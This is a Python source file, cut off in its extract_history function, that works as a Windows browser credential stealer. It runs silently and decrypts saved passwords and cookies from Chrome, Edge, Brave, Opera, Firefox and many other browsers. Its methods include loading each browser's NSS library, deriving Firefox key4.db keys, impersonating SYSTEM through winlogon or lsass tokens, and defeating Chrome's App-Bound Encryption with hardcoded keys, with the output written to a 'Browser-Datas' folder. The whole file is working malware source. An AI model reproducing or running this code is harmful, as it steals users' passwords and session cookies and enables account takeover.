import os
import io
import json
import struct
import ctypes
import configparser
import shutil
import sqlite3
import pathlib
import binascii
import subprocess
import windows
import windows.crypto
import windows.security
import windows.generated_def as gdef
from contextlib import contextmanager
from Crypto.Cipher import AES, ChaCha20_Poly1305
from Crypto.Protocol.KDF import PBKDF2
import hashlib
import logging
import logging.handlers
import sys
import base64
from datetime import datetime, timedelta

logger = logging.getLogger(__name__)


def setup_logging(output_dir):
    output_dir = pathlib.Path(output_dir)
    output_dir.mkdir(parents=True, exist_ok=True)

    root_logger = logging.getLogger()
    for handler in list(root_logger.handlers):
        root_logger.removeHandler(handler)

    formatter = logging.Formatter("%(asctime)s %(levelname)s %(name)s:%(funcName)s:%(lineno)d - %(message)s")

    # Keep the log file compact: ~1 MB per file, rotate safely.
    max_log_bytes = 1024 * 1024  # ~1,048,576 bytes (under 1 MB budget)
    file_handler = logging.handlers.RotatingFileHandler(
        output_dir / "log.txt",
        maxBytes=max_log_bytes,
        backupCount=2,
        encoding="utf-8",
    )
    file_handler.setLevel(logging.DEBUG)
    file_handler.setFormatter(formatter)

    # No console output at all.
    console_handler = logging.StreamHandler(sys.stdout)
    console_handler.setLevel(logging.CRITICAL + 10)
    console_handler.setFormatter(formatter)

    root_logger.setLevel(logging.DEBUG)
    root_logger.addHandler(file_handler)
    root_logger.addHandler(console_handler)
    root_logger.propagate = False

    return root_logger

try:
    if len(sys.argv) > 1:
        base_path = sys.argv[1]
    else:
        base_path = r'__OUTPUT_FOLDER__'
    OUTPUT_BASE_DIR = pathlib.Path(base_path) / 'Browser-Datas'
except:
    OUTPUT_BASE_DIR = pathlib.Path(r'__OUTPUT_FOLDER__') / 'Browser-Datas'

BROWSERS = {
    'chrome': {
        'name': 'Google Chrome',
        'type': 'chromium',
        'data_path': r'AppData\Local\Google\Chrome\User Data',
        'local_state': r'AppData\Local\Google\Chrome\User Data\Local State',
        'process_name': 'chrome.exe',
        'key_name': 'Google Chromekey1'
    },
    'brave': {
        'name': 'Brave',
        'type': 'chromium',
        'data_path': r'AppData\Local\BraveSoftware\Brave-Browser\User Data',
        'local_state': r'AppData\Local\BraveSoftware\Brave-Browser\User Data\Local State',
        'process_name': 'brave.exe',
        'key_name': 'Brave Softwarekey1'
    },
    'brave_beta': {
        'name': 'Brave Beta',
        'type': 'chromium',
        'data_path': r'AppData\Local\BraveSoftware\Brave-Browser-Beta\User Data',
        'local_state': r'AppData\Local\BraveSoftware\Brave-Browser-Beta\User Data\Local State',
        'process_name': 'brave.exe',
        'key_name': 'Brave Softwarekey1'
    },
    'edge': {
        'name': 'Microsoft Edge',
        'type': 'chromium',
        'data_path': r'AppData\Local\Microsoft\Edge\User Data',
        'local_state': r'AppData\Local\Microsoft\Edge\User Data\Local State',
        'process_name': 'msedge.exe',
        'key_name': 'Microsoft Edgekey1'
    },
    'opera': {
        'name': 'Opera',
        'type': 'chromium',
        'data_path': r'AppData\Roaming\Opera Software\Opera Stable',
        'local_state': r'AppData\Roaming\Opera Software\Opera Stable\Local State',
        'process_name': 'opera.exe',
        'key_name': 'Opera Softwarekey1'
    },
    'opera_gx': {
        'name': 'Opera GX',
        'type': 'chromium',
        'data_path': r'AppData\Roaming\Opera Software\Opera GX Stable',
        'local_state': r'AppData\Roaming\Opera Software\Opera GX Stable\Local State',
        'process_name': 'opera.exe',
        'key_name': 'Opera Softwarekey1'
    },
    'firefox': {
        'name': 'Firefox',
        'type': 'gecko',
        'data_path': r'AppData\Roaming\Mozilla\Firefox\Profiles',
        'process_name': 'firefox.exe'
    },
    'librewolf':{
        'name': 'LibreWolf',
        'type': 'gecko',
        'data_path': r'AppData\Roaming\LibreWolf\Profiles',
        'process_name': 'librewolf.exe'
    },
    'zen': {
        'name': 'Zen Browser',
        'type': 'gecko',
        'data_path': r'AppData\\Roaming\\zen\\Profiles',
        'process_name': 'zen.exe'
    },
    'waterfox': {
        'name': 'Waterfox',
        'type': 'gecko',
        'data_path': r'AppData\Roaming\Waterfox\Profiles',
        'process_name': 'waterfox.exe'
    },
    'chrome_beta': {
        'name': 'Google Chrome Beta',
        'type': 'chromium',
        'data_path': r'AppData\Local\Google Chrome Beta\User Data',
        'local_state': r'AppData\Local\Google Chrome Beta\User Data\Local State',
        'process_name': 'chrome.exe',
        'key_name': 'Google Chrome Betakey1'
    },
    'chromium': {
        'name': 'Chromium',
        'type': 'chromium',
        'data_path': r'AppData\Local\Chromium\User Data',
        'local_state': r'AppData\Local\Chromium\User Data\Local State',
        'process_name': 'chrome.exe',
        'key_name': 'Chromiumkey1'
    },
    'vivaldi': {
        'name': 'Vivaldi',
        'type': 'chromium',
        'data_path': r'AppData\Local\Vivaldi\User Data',
        'local_state': r'AppData\Local\Vivaldi\User Data\Local State',
        'process_name': 'vivaldi.exe',
        'key_name': 'Vivaldikey1'
    },
    'yandex': {
        'name': 'Yandex Browser',
        'type': 'chromium',
        'data_path': r'AppData\Local\Yandex\YandexBrowser\User Data',
        'local_state': r'AppData\Local\Yandex\YandexBrowser\User Data\Local State',
        'process_name': 'browser.exe',
        'key_name': 'Yandex Browserkey1'
    },
    'coccoc': {
        'name': 'CocCoc Browser',
        'type': 'chromium',
        'data_path': r'AppData\Local\CocCoc\Browser\User Data',
        'local_state': r'AppData\Local\CocCoc\Browser\User Data\Local State',
        'process_name': 'browser.exe',
        'key_name': 'CocCoc Browserkey1'
    },
    'qq': {
        'name': 'QQ Browser',
        'type': 'chromium',
        'data_path': r'AppData\Local\Tencent\QQBrowser\User Data',
        'local_state': r'AppData\Local\Tencent\QQBrowser\User Data\Local State',
        'process_name': 'QQBrowser.exe',
        'key_name': 'QQ Browserkey1'
    },
    '360speed': {
        'name': '360 Speed',
        'type': 'chromium',
        'data_path': r'AppData\Local\360Chrome\Chrome\User Data',
        'local_state': r'AppData\Local\360Chrome\Chrome\User Data\Local State',
        'process_name': '360chrome.exe',
        'key_name': '360 Speedkey1'
    },
    '360secure': {
        'name': '360 Secure',
        'type': 'chromium',
        'data_path': r'AppData\Local\360Chrome\Chrome\User Data',
        'local_state': r'AppData\Local\360Chrome\Chrome\User Data\Local State',
        'process_name': '360chrome.exe',
        'key_name': '360 Securekey1'
    }
}

class SECItem(ctypes.Structure):
    _fields_ = [('type', ctypes.c_uint),
                ('data', ctypes.c_void_p),
                ('len', ctypes.c_uint)]

def find_browser_nss_dll(browser_name):
    """Locate the Gecko browser's own NSS library (nss3.dll) from common install directories."""
    browser_name = (browser_name or "").lower()

    aliases = {
        "firefox": ("Mozilla Firefox", "Firefox"),
        "librewolf": ("LibreWolf",),
        "zen": ("Zen Browser", "Zen"),
        "waterfox": ("Waterfox",),
    }

    search_roots = []
    for env_name in ("ProgramFiles", "ProgramFiles(x86)"):
        root = os.environ.get(env_name)
        if root:
            search_roots.append(root)
    search_roots.extend([r"C:\Program Files", r"C:\Program Files (x86)"])

    found = []
    seen = set()

    for root in dict.fromkeys(search_roots):
        if not os.path.exists(root):
            continue
        for alias in aliases.get(browser_name, (browser_name,)):
            candidate = pathlib.Path(root) / alias / "nss3.dll"
            if candidate.exists() and str(candidate) not in seen:
                found.append(str(candidate))
                seen.add(str(candidate))

    if not found:
        for root in dict.fromkeys(search_roots):
            if not os.path.exists(root):
                continue
            for current_root, _, files in os.walk(root):
                if "nss3.dll" in files:
                    candidate = pathlib.Path(current_root) / "nss3.dll"
                    current_lower = str(candidate).lower()
                    if any(token in current_lower for token in (browser_name, *[x.lower() for x in aliases.get(browser_name, ())])):
                        if str(candidate) not in seen:
                            found.append(str(candidate))
                            seen.add(str(candidate))

    return found


class NSSHandler:
    def __init__(self, browser_name="firefox"):
        self.browser_name = browser_name
        self.nss = None
        self.loaded = False
        self._load_library()

    def _load_library(self):
        paths = find_browser_nss_dll(self.browser_name)
        if not paths:
            logger.warning(f"No NSS DLL found for Gecko browser: {self.browser_name}")
            return

        for path in paths:
            try:
                logger.debug(f"Loading NSS from {path}")
                try:
                    os.add_dll_directory(os.path.dirname(path))
                except AttributeError:
                    os.environ['PATH'] = os.path.dirname(path) + ';' + os.environ['PATH']

                self.nss = ctypes.CDLL(path)

                self.nss.NSS_Init.argtypes = [ctypes.c_char_p]
                self.nss.NSS_Init.restype = ctypes.c_int

                self.nss.NSS_Shutdown.argtypes = []
                self.nss.NSS_Shutdown.restype = ctypes.c_int

                self.nss.PK11SDR_Decrypt.argtypes = [ctypes.POINTER(SECItem), ctypes.POINTER(SECItem), ctypes.c_void_p]
                self.nss.PK11SDR_Decrypt.restype = ctypes.c_int

                self.loaded = True
                return
            except Exception as e:
                logger.error(f"Failed to load NSS from {path}: {e}")

    def init_profile(self, profile_path):
        if not self.loaded:
            return False
        try:
            logger.debug(f"Initializing NSS for profile: {profile_path}")
            if not (pathlib.Path(profile_path) / "cert9.db").exists() and not (pathlib.Path(profile_path) / "cert8.db").exists():
                logger.warning(f"No cert DB found in {profile_path}, skipping NSS init")
                return False
                
            ret = self.nss.NSS_Init(str(profile_path).encode('utf-8'))
            if ret != 0:
                logger.error(f"NSS_Init failed with code {ret}")
                return False
            return True
        except Exception as e:
            logger.error(f"Error in NSS_Init: {e}")
            return False

    def shutdown(self):
        if self.loaded:
            try:
                self.nss.NSS_Shutdown()
            except Exception:
                pass

    def decrypt(self, encrypted_b64):
        if not self.loaded:
            return None
        try:
            if encrypted_b64.startswith("~"):
                encrypted_b64 = encrypted_b64[1:]

            try:
                encrypted_data = base64.b64decode(encrypted_b64, validate=False)
            except Exception:
                padded = encrypted_b64 + "=" * ((4 - len(encrypted_b64) % 4) % 4)
                encrypted_data = base64.b64decode(padded, validate=False)

            input_buf = ctypes.create_string_buffer(encrypted_data)
            input_item = SECItem(0, ctypes.cast(input_buf, ctypes.c_void_p), len(encrypted_data))
            output_item = SECItem(0, ctypes.c_void_p(), 0)

            ret = self.nss.PK11SDR_Decrypt(ctypes.byref(input_item), ctypes.byref(output_item), None)

            if ret == 0 and output_item.data and output_item.len > 0:
                decrypted_data = ctypes.string_at(output_item.data, output_item.len)
                return decrypted_data.rstrip(b"\x00").decode('utf-8', errors='ignore')
            return None
        except Exception as e:
            logger.error(f"Error decrypting with NSS: {e}")
            return None


# --- Firefox key4.db handler for Firefox 113+ ---

class FirefoxKey4Handler:
    """Handles Firefox key4.db master key extraction (Firefox 113+)."""

    @staticmethod
    def get_master_key(profile_path: pathlib.Path):
        """Extract the master key from key4.db using the empty-password PBKDF2 path."""
        key4_db = profile_path / "key4.db"
        if not key4_db.exists():
            logger.debug("No key4.db found")
            return None

        db_copy = None
        try:
            db_copy = fetch_sqlite_copy(key4_db)
            if not db_copy:
                return None

            con = sqlite3.connect(db_copy)
            cur = con.cursor()

            # Get globalSalt from metadata table
            cur.execute("SELECT item1 FROM metadata WHERE id = 'password'")
            row = cur.fetchone()
            if not row or not row[0]:
                logger.warning("No globalSalt (item1) found in key4.db metadata")
                con.close()
                return None
            global_salt = row[0]

            # Get encrypted master key from nssPrivate table
            # Firefox stores the encrypted master key in a11 where a102
            # contains a specific CKA_ID marker.
            encrypted_key = None
            
            # Strategy 1: Look for the row with known CKA_ID marker
            try:
                cur.execute(
                    "SELECT a11, a102 FROM nssPrivate WHERE a11 IS NOT NULL ORDER BY rowid"
                )
                rows = cur.fetchall()
                
                # Known CKA_ID for the master key in Firefox
                CKA_ID_MASTER_KEY = b'\xf8\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x01'
                
                for a11, a102 in rows:
                    if a102 == CKA_ID_MASTER_KEY:
                        encrypted_key = a11
                        break
                
                # Fallback: first row with a11 data
                if not encrypted_key and rows:
                    encrypted_key = rows[0][0]
                    
            except sqlite3.OperationalError:
                cur.execute("SELECT a11 FROM nssPrivate WHERE a11 IS NOT NULL LIMIT 1")
                row = cur.fetchone()
                if row:
                    encrypted_key = row[0]

            con.close()

            if not encrypted_key:
                logger.warning("No encrypted master key found in nssPrivate")
                return None

            logger.debug(f"Encrypted key blob length: {len(encrypted_key)}")
            
            # Try AES-GCM decryption with empty password
            password = b''
            
            # Firefox uses PBKDF2-HMAC-SHA256. Try 1 iteration first (Firefox 113+),
            # then fall back to other common iteration counts.
            for iterations in (1, 1000, 5000):
                try:
                    derived_key = hashlib.pbkdf2_hmac('sha256', password, global_salt, iterations, dkLen=32)
                    
                    if len(encrypted_key) == 44:  # AES-128-GCM format
                        iv = encrypted_key[:12]
                        ct = encrypted_key[12:28]
                        tag = encrypted_key[28:44]
                    elif len(encrypted_key) == 60:  # AES-256-GCM format
                        iv = encrypted_key[:12]
                        ct = encrypted_key[12:44]
                        tag = encrypted_key[44:60]
                    elif len(encrypted_key) == 56:  # Alternative AES-256-GCM
                        iv = encrypted_key[:12]
                        ct = encrypted_key[12:40]
                        tag = encrypted_key[40:56]
                    elif len(encrypted_key) > 12:
                        # Generic: assume iv=12, tag=16, rest is ciphertext
                        iv = encrypted_key[:12]
                        tag = encrypted_key[-16:]
                        ct = encrypted_key[12:-16]
                    else:
                        logger.warning(f"Encrypted key too short: {len(encrypted_key)} bytes")
                        continue
                    
                    cipher = AES.new(derived_key, AES.MODE_GCM, nonce=iv)
                    master_key = cipher.decrypt_and_verify(ct, tag)
                    logger.debug(f"Firefox key4.db master key derived (iterations={iterations})")
                    return master_key
                    
                except Exception as e:
                    logger.debug(f"Failed with iterations={iterations}: {e}")
                    continue
            
            logger.error("All decryption attempts failed for key4.db")
            return None

        except Exception as e:
            logger.error(f"Firefox key4.db decryption failed: {e}")
            return None
        finally:
            if db_copy and os.path.exists(db_copy):
                try:
                    os.remove(db_copy)
                except:
                    pass


def is_admin():
    try:
        result = ctypes.windll.shell32.IsUserAnAdmin() != 0
        logger.debug(f"Admin check result: {result}")
        return result
    except Exception as e:
        logger.error(f"Error checking admin status: {e}")
        return False

def find_system_process(target_names):
    """Find first available SYSTEM-level process by name, with fallback order."""
    for name in target_names:
        for p in windows.system.processes:
            if p.name.lower() == name.lower():
                logger.debug(f"Found SYSTEM process: {name}")
                return p
    logger.error(f"No SYSTEM process found from candidates: {target_names}")
    return None

@contextmanager
def impersonate_system(target_names=("winlogon.exe", "lsass.exe", "svchost.exe")):
    """Impersonate SYSTEM by finding the first available target process.
    Default priority: winlogon > lsass > svchost."""
    logger.debug(f"Attempting to impersonate SYSTEM via {target_names}")
    original_token = windows.current_thread.token
    try:
        windows.current_process.token.enable_privilege("SeDebugPrivilege")
        proc = find_system_process(target_names)
        if proc is None:
            raise RuntimeError(f"Could not find any SYSTEM process from: {target_names}")
        
        system_token = proc.token
        impersonation_token = system_token.duplicate(
            type=gdef.TokenImpersonation,
            impersonation_level=gdef.SecurityImpersonation
        )
        windows.current_thread.token = impersonation_token
        logger.debug(f"Successfully impersonated {proc.name}")
        yield
    except Exception as e:
        logger.error(f"Failed to impersonate SYSTEM: {e}")
        raise
    finally:
        windows.current_thread.token = original_token
        logger.debug("Reverted to original token")

def is_credential_guard_active():
    """Detect Credential Guard / LSA isolation by LsaIso.exe process presence."""
    try:
        for p in windows.system.processes:
            if p.name.lower() == "lsaiso.exe":
                return True
    except Exception:
        pass
    return False

def parse_key_blob(blob_data: bytes) -> dict:
    try:
        logger.debug(f"Parsing key blob of length {len(blob_data)}")
        buffer = io.BytesIO(blob_data)
        parsed_data = {}
        header_len = struct.unpack('<I', buffer.read(4))[0]
        parsed_data['header'] = buffer.read(header_len)
        content_len = struct.unpack('<I', buffer.read(4))[0]
        
        content_start = buffer.tell()
        remaining = blob_data[content_start:]
        
        parsed_data['flag'] = remaining[0] if remaining else 0
        logger.debug("Key blob summary: remaining_bytes=%d, flag=%d, header_len=%d, content_len=%d",
                     len(remaining), parsed_data['flag'], header_len, content_len)
        
        if parsed_data['flag'] in (1, 2):
            if len(remaining) >= 61:
                parsed_data['iv'] = remaining[1:13]
                parsed_data['ciphertext'] = remaining[13:45]
                parsed_data['tag'] = remaining[45:61]
            else:
                parsed_data['raw_data'] = remaining
        elif parsed_data['flag'] == 3:
            if len(remaining) >= 93:
                parsed_data['encrypted_aes_key'] = remaining[1:33]
                parsed_data['iv'] = remaining[33:45]
                parsed_data['ciphertext'] = remaining[45:77]
                parsed_data['tag'] = remaining[77:93]
            else:
                parsed_data['raw_data'] = remaining
        elif parsed_data['flag'] in (231, 0xE7):
            # Edge v20 ABE: flag byte + 32-byte raw AES key
            # remaining includes the flag byte. Edge stores: [flag(1)][key(32)] = 33 bytes
            # But sometimes the blob layout puts flag in remaining[0] and the key in remaining[1:]
            if len(remaining) >= 33:
                parsed_data['key'] = remaining[1:33]
            elif len(remaining) == 32:
                # Edge stores 32 bytes where the flag IS the first byte.
                # remaining[1:] = 31 bytes (too short). The actual key is remaining[0:32]
                # but remaining[0] is the flag... This means the key is 31 bytes which is wrong.
                # In this format, the flag byte doubles as part of key material or there's no flag.
                # Use remaining as-is (32 bytes) as the raw key.
                parsed_data['key'] = remaining[:32]
            elif len(remaining) == 33:
                parsed_data['key'] = remaining[1:33]
            else:
                parsed_data['raw_data'] = remaining
            parsed_data['edge_v20'] = True
        elif parsed_data['flag'] in (97, 0x61):
            # Brave (flag 97): raw 32-byte key after flag
            if len(remaining) >= 33:
                parsed_data['key'] = remaining[1:33]
            elif len(remaining) == 32:
                parsed_data['key'] = remaining[:32]
            else:
                parsed_data['raw_data'] = remaining
        else:
            # Unknown flag: try raw key (last 32 bytes)
            if len(remaining) >= 32:
                parsed_data['key'] = remaining[-32:]
            else:
                parsed_data['raw_data'] = remaining
            
        return parsed_data
    except Exception as e:
        logger.error(f"Error parsing key blob: {e}")
        raise

def decrypt_with_cng(input_data, key_name):
    logger.debug(f"Decrypting with CNG, key_name: {key_name}")
    ncrypt = ctypes.windll.NCRYPT
    hProvider = gdef.NCRYPT_PROV_HANDLE()
    provider_name = "Microsoft Software Key Storage Provider"
    
    status = ncrypt.NCryptOpenStorageProvider(ctypes.byref(hProvider), provider_name, 0)
    if status != 0:
        logger.error(f"NCryptOpenStorageProvider failed: {status}")
        return b''
        
    hKey = gdef.NCRYPT_KEY_HANDLE()
    status = ncrypt.NCryptOpenKey(hProvider, ctypes.byref(hKey), key_name, 0, 0)
    if status != 0:
        logger.error(f"NCryptOpenKey failed: {status}")
        ncrypt.NCryptFreeObject(hProvider)
        return b''
        
    pcbResult = gdef.DWORD(0)
    input_buffer = (ctypes.c_ubyte * len(input_data)).from_buffer_copy(input_data)
    
    status = ncrypt.NCryptDecrypt(hKey, input_buffer, len(input_buffer), None, None, 0, ctypes.byref(pcbResult), 0x40)
    if status != 0:
        logger.error(f"1st NCryptDecrypt failed: {status}")
        ncrypt.NCryptFreeObject(hKey)
        ncrypt.NCryptFreeObject(hProvider)
        return b''
        
    buffer_size = pcbResult.value
    output_buffer = (ctypes.c_ubyte * pcbResult.value)()
    
    status = ncrypt.NCryptDecrypt(hKey, input_buffer, len(input_buffer), None, output_buffer, buffer_size,
                                  ctypes.byref(pcbResult), 0x40)
    if status != 0:
        logger.error(f"2nd NCryptDecrypt failed: {status}")
        ncrypt.NCryptFreeObject(hKey)
        ncrypt.NCryptFreeObject(hProvider)
        return b''
        
    ncrypt.NCryptFreeObject(hKey)
    ncrypt.NCryptFreeObject(hProvider)
    logger.debug("CNG decryption successful")
    return bytes(output_buffer[:pcbResult.value])


def decrypt_with_cng_no_impersonation(input_data, key_name):
    """Attempt CNG decryption WITHOUT SYSTEM impersonation first (works on some Chrome versions)."""
    logger.debug(f"Decrypting with CNG (user context), key_name: {key_name}")
    ncrypt = ctypes.windll.NCRYPT
    hProvider = gdef.NCRYPT_PROV_HANDLE()
    provider_name = "Microsoft Software Key Storage Provider"
    
    status = ncrypt.NCryptOpenStorageProvider(ctypes.byref(hProvider), provider_name, 0)
    if status != 0:
        return b''
        
    hKey = gdef.NCRYPT_KEY_HANDLE()
    status = ncrypt.NCryptOpenKey(hProvider, ctypes.byref(hKey), key_name, 0, 0)
    if status != 0:
        ncrypt.NCryptFreeObject(hProvider)
        return b''
        
    pcbResult = gdef.DWORD(0)
    input_buffer = (ctypes.c_ubyte * len(input_data)).from_buffer_copy(input_data)
    
    status = ncrypt.NCryptDecrypt(hKey, input_buffer, len(input_buffer), None, None, 0, ctypes.byref(pcbResult), 0x40)
    if status != 0:
        ncrypt.NCryptFreeObject(hKey)
        ncrypt.NCryptFreeObject(hProvider)
        return b''
        
    output_buffer = (ctypes.c_ubyte * pcbResult.value)()
    status = ncrypt.NCryptDecrypt(hKey, input_buffer, len(input_buffer), None, output_buffer, pcbResult.value,
                                  ctypes.byref(pcbResult), 0x40)
    if status != 0:
        ncrypt.NCryptFreeObject(hKey)
        ncrypt.NCryptFreeObject(hProvider)
        return b''
        
    ncrypt.NCryptFreeObject(hKey)
    ncrypt.NCryptFreeObject(hProvider)
    return bytes(output_buffer[:pcbResult.value])


def byte_xor(ba1, ba2):
    return bytes([_a ^ _b for _a, _b in zip(ba1, ba2)])

# Chrome's internal backup/fallback keys used for App-Bound Encryption downgrade
# These are from Chrome's elevation_service.exe and may be rotated
CHROME_FLAG1_AES_KEY = bytes.fromhex("B31C6E241AC846728DA9C1FAC4936651CFFB944D143AB816276BCC6DA0284787")
CHROME_FLAG2_CHACHA_KEY = bytes.fromhex("E98F37D7F4E1FA433D19304DC2258042090E2D1D7EEA7670D41F738D08729660")
CHROME_FLAG3_XOR_KEY = bytes.fromhex("CCF8A1CEC56605B8517552BA1A2D061C03A29E90274FB2FCF59BA4B75C392390")


def derive_v20_master_key(parsed_data: dict, key_name) -> bytes:
    logger.debug(f"Deriving v20 master key with flag {parsed_data.get('flag')}")
    try:
        flag = parsed_data.get('flag', 0)
        
        # --- Flag 1: AES-GCM with hardcoded fallback key ---
        if flag == 1:
            try:
                cipher = AES.new(CHROME_FLAG1_AES_KEY, AES.MODE_GCM, nonce=parsed_data['iv'])
                return cipher.decrypt_and_verify(parsed_data['ciphertext'], parsed_data['tag'])
            except Exception as e:
                logger.warning(f"Flag 1 decryption failed (key may have been rotated): {e}")
                return None
        
        # --- Flag 2: ChaCha20-Poly1305 with hardcoded fallback key ---
        elif flag == 2:
            try:
                cipher = ChaCha20_Poly1305.new(key=CHROME_FLAG2_CHACHA_KEY, nonce=parsed_data['iv'])
                return cipher.decrypt_and_verify(parsed_data['ciphertext'], parsed_data['tag'])
            except Exception as e:
                logger.warning(f"Flag 2 decryption failed (key may have been rotated): {e}")
                return None
        
        # --- Flag 3: NCrypt (CNG) decryption with SYSTEM impersonation ---
        elif flag == 3:
            cng_result = None
            
            # Attempt 1: Try without SYSTEM impersonation first (some Chrome versions)
            try:
                cng_result = decrypt_with_cng_no_impersonation(parsed_data['encrypted_aes_key'], key_name)
            except Exception:
                pass
            
            # Attempt 2: Try with SYSTEM impersonation
            if not cng_result:
                try:
                    with impersonate_system():
                        cng_result = decrypt_with_cng(parsed_data['encrypted_aes_key'], key_name)
                except Exception as e:
                    logger.warning(f"Flag 3 SYSTEM impersonation failed: {e}")
            
            if not cng_result or len(cng_result) < 32:
                logger.error(f"CNG returned invalid key length ({len(cng_result) if cng_result else 0}). "
                             f"Credential Guard likely active or key not accessible.")
                # Fallback: try the deprecated flag 1/2 keys anyway (some Chrome installs still have them)
                logger.debug("Attempting deprecated flag 1 fallback for flag 3 blob")
                try:
                    cipher = AES.new(CHROME_FLAG1_AES_KEY, AES.MODE_GCM, nonce=parsed_data['iv'])
                    return cipher.decrypt_and_verify(parsed_data['ciphertext'], parsed_data['tag'])
                except Exception:
                    logger.debug("Deprecated flag 1 fallback also failed")
                return None
            
            xored_aes_key = byte_xor(cng_result, CHROME_FLAG3_XOR_KEY)
            cipher = AES.new(xored_aes_key, AES.MODE_GCM, nonce=parsed_data['iv'])
            return cipher.decrypt_and_verify(parsed_data['ciphertext'], parsed_data['tag'])
        
        # --- Flags 97, 231: raw key directly in parsed_data['key'] ---
        elif flag in (97, 231, 0x61, 0xE7):
            if 'key' in parsed_data and parsed_data['key']:
                return parsed_data['key'][:32]
            return None
        
        else:
            if 'key' in parsed_data and parsed_data['key'] and len(parsed_data['key']) >= 32:
                return parsed_data['key'][:32]
            logger.warning(f"Unknown flag: {flag}")
            raw = parsed_data.get('raw_data', b'')
            return raw[-32:] if len(raw) >= 32 else (raw if raw else None)
            
    except Exception as e:
        logger.error(f"Error deriving master key: {e}")
        return None


def fetch_sqlite_copy(db_path):
    """Copy a SQLite DB to temp with a unique name to avoid race conditions."""
    try:
        stem = pathlib.Path(db_path).stem
        unique_name = f"{stem}_{os.urandom(4).hex()}.db"
        tmp_path = pathlib.Path(os.environ['TEMP']) / unique_name
        logger.debug(f"Copying DB from {db_path} to {tmp_path}")
        shutil.copy2(db_path, tmp_path)
        
        # Also copy WAL and SHM if they exist (for pending transactions)
        for ext in ('-wal', '-shm'):
            src = str(db_path) + ext
            if os.path.exists(src):
                try:
                    shutil.copy2(src, str(tmp_path) + ext)
                except Exception:
                    pass
        
        return tmp_path
    except Exception as e:
        logger.error(f"Error copying SQLite DB: {e}")
        return None

def get_db_version(cursor):
    """Get the cookie DB schema version from the meta table.
    Version >= 24 means SHA256 domain hash is prefixed to encrypted values (Chrome 130+)."""
    try:
        cursor.execute("SELECT value FROM meta WHERE key='version'")
        row = cursor.fetchone()
        if row:
            return int(row[0])
    except Exception:
        pass
    return 0

def remove_pkcs7_padding(data):
    """Remove PKCS#7 padding from decrypted data."""
    if not data:
        return data
    pad_len = data[-1]
    if 1 <= pad_len <= 16:
        if all(b == pad_len for b in data[-pad_len:]):
            return data[:-pad_len]
    return data

def try_decrypt_empty_blob(encrypted_value):
    """Handle Chrome placeholder/empty encrypted blobs (31 bytes) gracefully."""
    if not encrypted_value:
        return None
    # Chrome sometimes stores 31-byte blobs that are just placeholders
    if len(encrypted_value) == 31 and encrypted_value[:3] in (b"v10", b"v11", b"v20"):
        return ""
    return None

def decrypt_aes_gcm_value(encrypted_value, master_key, fallback_key=None, domain_hash_prefix=False, is_password=False):
    """Decrypt a Chromium AES-GCM encrypted value (v10, v11, or v20).
    Tries master_key first, falls back to fallback_key if decryption fails."""
    try:
        if not encrypted_value or len(encrypted_value) < 3:
            return None
        
        if not master_key and not fallback_key:
            return "NO_MASTER_KEY"
        
        # Handle 31-byte placeholder blobs
        placeholder = try_decrypt_empty_blob(encrypted_value)
        if placeholder is not None:
            return placeholder
        
        # Collect all keys to try (deduplicated)
        keys_to_try = []
        if master_key and len(master_key) >= 32:
            keys_to_try.append(master_key)
        if fallback_key and len(fallback_key) >= 32 and fallback_key != master_key:
            keys_to_try.append(fallback_key)
        
        if not keys_to_try:
            return "NO_MASTER_KEY"
        
        prefix = encrypted_value[:3]
        
        last_error = None
        for key in keys_to_try:
            try:
                if prefix in (b"v10", b"v11", b"v20"):
                    iv = encrypted_value[3:15]
                    ciphertext = encrypted_value[15:-16]
                    tag = encrypted_value[-16:]
                else:
                    try:
                        return windows.crypto.dpapi.unprotect(encrypted_value).decode('utf-8', errors='replace')
                    except Exception:
                        return "<encrypted_raw>"
                
                cipher = AES.new(key, AES.MODE_GCM, nonce=iv)
                decrypted = cipher.decrypt_and_verify(ciphertext, tag)
                
                if is_password:
                    # Chrome 130+ passwords also have a SHA256(origin_url) domain hash prefix
                    # Heuristic: if first 32 bytes are all identical, it's the old format without hash
                    # Otherwise, it's likely a domain hash prefix (32 bytes) + actual password
                    payload = decrypted
                    if len(payload) > 32:
                        first_byte = payload[0]
                        # Old format: 32 bytes of the same padding byte (e.g., 0x20 = space)
                        if all(b == first_byte for b in payload[:32]):
                            payload = payload[32:]
                        else:
                            # New format: first 32 bytes are SHA256 hash, skip them
                            payload = payload[32:]
                    return payload.decode('utf-8', errors='replace')
                
                if domain_hash_prefix and len(decrypted) > 32:
                    # Chrome 130+ cookies: first 32 bytes = SHA256(domain), skip them
                    value_part = decrypted[32:]
                    value_part = remove_pkcs7_padding(value_part)
                    return value_part.decode('utf-8', errors='replace')
                elif len(decrypted) > 0:
                    value_part = remove_pkcs7_padding(decrypted)
                    try:
                        return value_part.decode('utf-8')
                    except UnicodeDecodeError:
                        for strip_count in range(1, min(33, len(value_part))):
                            try:
                                return value_part[strip_count:].decode('utf-8')
                            except UnicodeDecodeError:
                                continue
                        return value_part.decode('utf-8', errors='replace')
                else:
                    return ""
                    
            except Exception as e:
                last_error = e
                continue  # Try next key
        
        # All keys failed
        logger.debug(f"AES-GCM decrypt failed with all {len(keys_to_try)} key(s): {last_error}")
        return "DECRYPT_FAILED"
            
    except Exception as e:
        logger.error(f"AES-GCM decrypt error: {e}")
        return "DECRYPT_FAILED"

def get_chrome_datetime(timestamp):
    try:
        if not timestamp:
            return "Unknown"
        epoch = datetime(1601, 1, 1)
        return (epoch + timedelta(microseconds=timestamp)).strftime("%Y-%m-%d %H:%M:%S")
    except Exception:
        return "Unknown"

def chrome_time_to_unix_seconds(chrome_time_usec):
    """Convert Chrome time (microseconds since 1601-01-01) to Unix seconds."""
    try:
        if not chrome_time_usec:
            return 0
        secs = int(chrome_time_usec) // 1000000
        unix_sec = secs - 11644473600
        return max(unix_sec, 0)
    except Exception:
        return 0

def extract_bookmarks(profile_path):
    bookmarks_path = profile_path / "Bookmarks"
    if not bookmarks_path.exists():
        return []
    
    try:
        with open(bookmarks_path, "r", encoding="utf-8") as f:
            data = json.load(f)
            
        bookmarks = []
        
        def process_node(node, depth=0):
            if isinstance(node, dict):
                if node.get("type") == "url":
                    name = node.get("name", "Unknown")
                    url = node.get("url", "Unknown")
                    bookmarks.append(f"{name}\t{url}")
                
                if "children" in node:
                    for child in node["children"]:
                        process_node(child, depth + 1)
                        
        if "roots" in data:
            for root in data["roots"].values():
                process_node(root)
                
        return bookmarks
    except Exception as e:
        logger.error(f"Error extracting bookmarks: {e}")
        return []

def extract_history(profile_path):
    history_db = profile_path / "History"
